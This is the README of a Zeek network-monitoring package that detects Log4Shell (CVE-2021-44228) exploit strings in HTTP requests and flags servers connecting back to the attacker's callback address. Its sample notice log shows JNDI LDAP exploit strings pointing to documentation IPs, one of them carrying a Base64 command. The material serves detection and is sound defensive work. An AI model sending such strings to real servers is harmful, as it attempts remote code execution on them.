==========================================================
Zeek package to detect Log4j (CVE-2021-44228) exploitation
==========================================================

Finds Log4Shell exploit strings (``${jndi:...}`` and obfuscated forms) in
HTTP requests, takes the callback address or domain out of them, and then
watches for the attacked server connecting to that callback: the sign that
the exploit worked.

What it reports
---------------

``Log4j::Attempt``
    An HTTP header contains an exploit string. Once per client, server and
    header name in 15 minutes (``Log4j::attempt_suppress_for``).

``Log4j::POST``
    A POST request whose URI contains an exploit string.

``Log4j::log4jURI``
    A request URI with a ``jndi:ldap://<address>:<port>/Basic/Command/Base64/...``
    callback.

``Log4j::Base64Callback``
    A request URI with a Base64 command. The message has it decoded.

``Log4j::CallBackIP``
    The callback address found in an exploit string. ``src`` is that
    address. Once per attacking host and minute.

``Log4j::CallBack``
    A connection from anywhere to a callback address **and port** that an
    earlier exploit string named, when that address is not local. This is
    the one to act on: a server reached out to the attacker's listener.

Callback addresses, URLs and domains are also added to the Intel framework
(source ``log4jScript``), so later sightings show up in ``intel.log``.

Example (from the test trace; messages shortened)::

    id.orig_h      id.resp_h     note                   msg
    198.51.100.9   10.1.0.20     Log4j::Attempt         Malicious USER-AGENT ${jndi:ldap://203.0.113.50:1389/a} seen from host 198.51.100.9
    198.51.100.9   10.1.0.20     Log4j::CallBackIP      Callback IP [203.0.113.50] seen from host 198.51.100.9 with payload of ...
    10.1.0.20      203.0.113.50  Log4j::CallBack        Possible Successful Callback seen [203.0.113.50:1389/tcp] : attack connection ...
    198.51.100.12  10.1.0.20     Log4j::Base64Callback  GET http:///?x=${jndi:ldap://203.0.113.52:1389/Basic/Command/Base64/ZWNobyB0ZXN0MQ==} [Decoded as echo test1]

Installation
------------

::

    zkg install https://github.com/initconf/log4j

or copy the directory somewhere on ``ZEEKPATH`` and add to ``local.zeek``::

    @load log4j/scripts

``Site::local_nets`` must describe your network: connections to callback
addresses inside it are not reported as ``CallBack``.

Options
-------

``Log4j::resolve_domains`` (default ``F``)
    When an exploit string names a domain instead of an address, resolve it
    to learn the callback addresses. **Off by default, on purpose:** the
    lookup is made by the sensor, and a DNS query for the attacker's domain
    is exactly what attackers watch for as proof that a target is
    vulnerable. With ``F`` the domain is still remembered
    (``Log4j::malware_domains``) and added to the Intel framework, but
    ``CallBackIP`` and ``CallBack`` are only raised for callbacks given as
    addresses.

``Log4j::attempt_suppress_for`` (default 15 minutes)
    Suppression of ``Attempt``. Every exploit string is parsed for its
    callback target whether or not a notice is raised.

``Log4j::log4j_regexp``
    The pattern for ``log4jURI``. An ``option``: it can be changed at run
    time through the Config framework.

``Log4j::log4j_postBody``
    The pattern that counts as an exploit string in headers and POST URIs.

The package only logs its notices. Add your own ``Notice::policy`` hook for
mail or blocking.

Cluster
-------

A worker that finds a callback address sends it to the manager, which
passes it to all workers, so the callback connection is reported whichever
worker sees it. The cluster test checks this: one worker gets only the
attempts, another only the callback connection, and the notices are the
same as in a standalone run. A worker that starts later does not get
callback addresses learned before.

Limits
------

- HTTP only, and only what Zeek can see: exploit strings sent over TLS or
  in other protocols are not found.
- Request bodies are not inspected, only headers and URIs.
- The pattern for exploit strings is broad (any ``{$...}``); expect some
  ``Attempt`` notices for harmless headers.
- The table of callback addresses never expires.
- The URL in ``log4jURI`` and ``Base64Callback`` has no host name
  (``http:///...``): the check runs before the Host header is seen.
- The package adds two columns, ``method`` and ``URL``, to ``notice.log``.
- With ``resolve_domains = F``, a callback given as a domain produces no
  ``CallBack`` notice; look for the domain in ``intel.log`` and ``dns.log``.

Tests
-----

::

    cd tests && btest -d

Five tests on synthetic traces: the whole chain, domains not being
resolved, suppression, bare mode together with loading from a directory of
another name, and a cluster of manager, proxy and two workers (ZeroMQ;
skipped when Zeek has no ZeroMQ cluster backend). They need btest and an
installed Zeek, no Zeek source tree. Passed on Zeek 8.1.1, 8.2.1, 9.0-dev
and 9.1-dev; ``zkg.meta`` asks for 8.1 or later because older versions were
not tested.

The traces are built by ``tests/Traces/make-trace.py`` (python3, standard
library only) and come out byte for byte the same on every run.

Credits
-------

The payload parser in ``scripts/base.zeek`` is adapted from Corelight's
CVE-2021-44228 package.
